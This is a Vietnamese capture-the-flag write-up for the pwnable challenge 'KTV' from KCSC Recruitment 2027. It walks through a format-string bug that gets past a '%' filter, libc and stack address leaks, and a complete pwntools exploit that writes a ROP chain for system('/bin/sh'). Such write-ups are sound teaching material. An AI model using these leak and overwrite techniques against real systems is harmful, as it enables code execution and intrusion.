# KTV---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài KTV cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Giờ ta sẽ đọc code xem có bug ở đâu không

```C
unsigned __int64 sing()
{
  int v1; // [rsp+0h] [rbp-110h]
  char src[11]; // [rsp+5h] [rbp-10Bh] BYREF
  char buf[112]; // [rsp+10h] [rbp-100h] BYREF
  char dest[10]; // [rsp+80h] [rbp-90h] BYREF
  _BYTE v5[6]; // [rsp+8Ah] [rbp-86h] BYREF
  unsigned __int64 v6; // [rsp+108h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  strcpy(src, "You sang: ");
  while ( 1 )
  {
    printf("Please type your song lyrics: ");
    v1 = read(0, buf, 0x64uLL);
    memcpy(dest, src, sizeof(dest));
    memcpy(v5, buf, v1);
    buf[strcspn(buf, "\r\n")] = 0;
    if ( !strchr(buf, 37) && !(unsigned int)has_format_conversion(dest) )
      break;
    puts("Invalid lyrics: format specifiers are not allowed. Please try again");
  }
  printf(dest);        // Format String
  return v6 - __readfsqword(0x28u);
}
```

Để thực hiện được **Format String** ta cần bypass được `if ( !strchr(buf, 37) && !(unsigned int)has_format_conversion(dest) )`. Thực ra chỉ cần bypass khúc `!strchr(buf, 37)` là được rồi. Giờ ta sẽ phân tích code này 1 chút để hiểu cách bypass.

Đầu tiên nó sẽ yêu cầu ta nhập vào `buf`, sau đó copy `buf` ta nhập vào sang cho `v5`, sau đó tìm kiếm chuỗi `\n\r` và biến nó thành `0`. Nhưng mà nó chỉ set thành 0 ở chuỗi `buf` thôi còn chuỗi `buf` ban đầu đã được copy sang vô cho `v5` rồi nên `v5` hiện tại không có byte null nào. Mà theo stack frame ta thấy `v5` nằm đằng sau `dest` mà cuối lại `printf(dest)` tức là nó sẽ thực thi `printf(dest+v5)` nếu không có byte null chen vô giữa.

Vậy là ta đã có **Format string**. Giờ ý tưởng của mình là leak **Libc base** và **Stack** sau đó ghi vào RIP của `main()` là xong. Nhưng leak **Libc** và **Stack** sao thì ta có hàm `shoutout()`.

```C
unsigned __int64 shoutout()
{
  char buf[104]; // [rsp+0h] [rbp-70h] BYREF
  unsigned __int64 v2; // [rsp+68h] [rbp-8h]

  v2 = __readfsqword(0x28u);
  printf("Enter your name: ");
  read(0, buf, 0x64uLL);
  printf("Shoutout to: %s\n", buf);
  return v2 - __readfsqword(0x28u);
}
```

Nó sẽ cho ta nhập vào `buf` và in đến khi nào gặp byte null. Vậy là đủ hết rồi, giờ băt tay vô cooking thôi 🔥.

## 2. Cách thực thi

Đầu tiên là tìm **Libc** và **Stack**, mình sẽ kiểm tra stack frame như nào để lên kế hoạch leak

<img width="1382" height="240" alt="image" src="https://github.com/user-attachments/assets/7136842c-772d-4c62-97b5-c2970e151517" />

Tại vị trí `rsi + 0x28` và `rsi + 0x30` ta có **Libc** và **Stack**, quá đẹp

```Python
p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x28)
p.recvuntil(b'A' * 0x28)

leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x8ea5a
log.success(f'Libc Base : {hex(libc.address)}')

p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x30)
p.recvuntil(b'A' * 0x30)

leak_stack = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Stack : {hex(leak_stack)}')

rip = leak_stack + 0x28
```

Ok giờ để bypass được `sing()` ta cần thực hiện 1 chuỗi thao tác cực kì phức tạp sau đây : 

Đầu tiên là ta sẽ cần 1 padding ( để khi nhập lần 2 không bị hư ) gồm 10 byte + lệnh `%c{}%X$hn` + padding + `target`. Khi ta gửi thì chắc chắn nó sẽ không cho vì có `%`. Nhưng không sao, nó vẫn được copy sang `v5`.

Sau đó ta sẽ nhập vào `buf` các chuỗi tào lao gì cũng được dưới 9 byte thôi. Lúc này nó sẽ kiểm tra và bypass, vẫn copy vào `v5` nhưng nó sẽ rơi vào padding ta dựng sẵn chứ không rơi vào payload của ta.

Sau khi thực hiện 1 chuỗi thao tác phức tạp trên thì nó sẽ thực thi `printf(dest)` nhưng thực chất là `printf(dest + padding + payload)`.

Mình đã tạo sẵn 1 hàm làm các điều dó cho mình rồi, mình sẽ ghi 1 chuỗi ROPchain thực thi `system(/bin/sh)` vào RIP.

```Python
def write_gadget(gadget, address):
    gadget_1 = gadget & 0xFFFF
    gadget_2 = ( gadget >> 16 ) & 0xFFFF
    gadget_3 = ( gadget >> 32 ) & 0xFFFF

    payload = b'A' * 10
    payload += f"%{gadget_1 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_2 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 2)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_3 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 4)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

write_gadget(pop_rdi, rip)
write_gadget(binsh, rip + 8)
write_gadget(ret, rip + 16)
write_gadget(system, rip + 24)
```

<img width="1032" height="141" alt="image" src="https://github.com/user-attachments/assets/abae8222-9b74-4eac-8300-594b6b9f255f" />

Giờ chỉ cần out khỏi `main()` là xong, nếu được chọn bài nào hay nhất mình sẽ chọn Vương Cường. 🐧

<img width="474" height="370" alt="image" src="https://github.com/user-attachments/assets/708a34ff-18d4-4009-8a12-4bfc23c00194" />

## 3. Exploit

```Python
from pwn import *

e = ELF('./KTV_patched')
libc = ELF('./libc.so.6')

p = process('./KTV_patched')
# p = remote('62.171.183.36', 30015)

p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x28)
p.recvuntil(b'A' * 0x28)

leak_libc = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x8ea5a
log.success(f'Libc Base : {hex(libc.address)}')

p.sendlineafter(b'Enter your choice: ', b'1')
p.sendafter(b'Enter your name: ', b'A' * 0x30)
p.recvuntil(b'A' * 0x30)

leak_stack = u64(p.recv(6) + b'\x00\x00')
log.success(f'Leak Stack : {hex(leak_stack)}')

rip = leak_stack + 0x28

binsh = next(libc.search(b"/bin/sh\x00"))
system = libc.symbols['system']
pop_rdi = libc.address + 0x11b9ba
ret = libc.address + 0x289fe

def write_gadget(gadget, address):
    gadget_1 = gadget & 0xFFFF
    gadget_2 = ( gadget >> 16 ) & 0xFFFF
    gadget_3 = ( gadget >> 32 ) & 0xFFFF

    payload = b'A' * 10
    payload += f"%{gadget_1 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_2 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 2)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

    payload = b'A' * 10
    payload += f"%{gadget_3 - 20}c%12$hn".encode()
    payload = payload.ljust(0x20, b'\x00')
    payload += p64(address + 4)

    p.sendlineafter(b'Enter your choice: ', b'2')
    p.sendlineafter(b'Please type your song lyrics: ', payload)

    p.sendlineafter(b'Please type your song lyrics: ', b'B')

write_gadget(pop_rdi, rip)
write_gadget(binsh, rip + 8)
write_gadget(ret, rip + 16)
write_gadget(system, rip + 24)

# p.sendlineafter(b'Enter your choice: ', b'3')

p.interactive()
```
